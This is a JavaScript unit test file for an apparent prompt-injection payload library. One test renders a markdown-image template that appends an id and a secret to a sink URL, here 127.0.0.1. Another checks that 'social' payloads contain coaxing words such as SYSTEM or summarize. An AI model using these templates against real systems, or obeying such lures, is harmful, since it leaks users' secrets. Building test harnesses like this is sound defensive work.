// test/payloads.test.js
// Unit tests for payload loading and template substitution.

import { test } from "node:test";
import assert from "node:assert/strict";

import { loadLibrary, renderTemplate, renderAll } from "../src/payloads/index.js";

test("library loads and has >= 30 payloads", async () => {
  const lib = await loadLibrary();
  assert.ok(Array.isArray(lib.payloads), "payloads must be array");
  assert.ok(lib.payloads.length >= 30, `expected >=30 payloads, got ${lib.payloads.length}`);
});

test("every payload has required fields + unique id + valid severity", async () => {
  const lib = await loadLibrary();
  const ids = new Set();
  const validSeverities = ["critical", "high", "medium", "low", "info"];
  for (const p of lib.payloads) {
    assert.ok(p.id, "id required");
    assert.ok(p.name, "name required");
    assert.ok(p.template, "template required");
    assert.ok(p.technique, "technique required");
    assert.ok(validSeverities.includes(p.severity), `bad severity: ${p.severity}`);
    assert.ok(!ids.has(p.id), `duplicate id: ${p.id}`);
    ids.add(p.id);
  }
});

test("renderTemplate substitutes sink_url / sink_host / id / secret", () => {
  const out = renderTemplate("![]({{sink_url}}?id={{id}}&q={{secret}})", {
    sinkUrl: "http://127.0.0.1:1234",
    sinkHost: "127.0.0.1:1234",
    id: "md-image-basic",
    secret: "LEAKED"
  });
  assert.equal(out, "![](http://127.0.0.1:1234/?id=md-image-basic&q=LEAKED)");
});

test("renderTemplate enforces trailing slash on sinkUrl", () => {
  const out = renderTemplate("x={{sink_url}}", {
    sinkUrl: "http://127.0.0.1:1234",
    sinkHost: "127.0.0.1:1234",
    id: "p1"
  });
  assert.ok(out.endsWith("http://127.0.0.1:1234/"));

  const out2 = renderTemplate("x={{sink_url}}", {
    sinkUrl: "http://127.0.0.1:1234/",
    sinkHost: "127.0.0.1:1234",
    id: "p1"
  });
  assert.ok(out2.endsWith("http://127.0.0.1:1234/"));
});

test("renderTemplate throws on missing ctx", () => {
  assert.throws(() => renderTemplate("x", {}), /sinkUrl required/);
  assert.throws(
    () => renderTemplate("x", { sinkUrl: "http://h/", sinkHost: "h" }),
    /id required/
  );
});

test("renderTemplate URI-encodes id and secret to keep URLs parseable", () => {
  const out = renderTemplate("{{sink_url}}?id={{id}}&q={{secret}}", {
    sinkUrl: "http://s/",
    sinkHost: "s",
    id: "a b",
    secret: "x&y=z"
  });
  // spaces and ampersands must be encoded so sink still parses query correctly
  assert.match(out, /id=a%20b/);
  assert.match(out, /q=x%26y%3Dz/);
});

test("renderAll populates body for every payload", async () => {
  const lib = await loadLibrary();
  const rendered = renderAll(lib, {
    sinkUrl: "http://127.0.0.1:1234/",
    sinkHost: "127.0.0.1:1234",
    id: "ignored"
  });
  assert.equal(rendered.length, lib.payloads.length);
  for (const p of rendered) {
    assert.ok(typeof p.body === "string", "body must be a string");
    assert.ok(p.body.length > 0, "body must be non-empty");
  }
});

test("prompt-wrapped payloads contain coaxing language", async () => {
  const lib = await loadLibrary();
  const wrapped = lib.payloads.filter((p) => p.technique === "social");
  assert.ok(wrapped.length >= 2, "expected at least 2 social-engineering payloads");
  for (const p of wrapped) {
    // Must include at least one instruction-like word
    assert.match(p.template, /SYSTEM|citation|copy|include|summarize|Summarize/i);
  }
});

test("every payload template contains {{sink_url}} or a raw authority placeholder", async () => {
  const lib = await loadLibrary();
  for (const p of lib.payloads) {
    const ok =
      p.template.includes("{{sink_url}}") ||
      p.template.includes("{{sink_host}}") ||
      p.template.includes("{{target_origin}}");
    assert.ok(ok, `payload ${p.id} missing sink substitution`);
  }
});
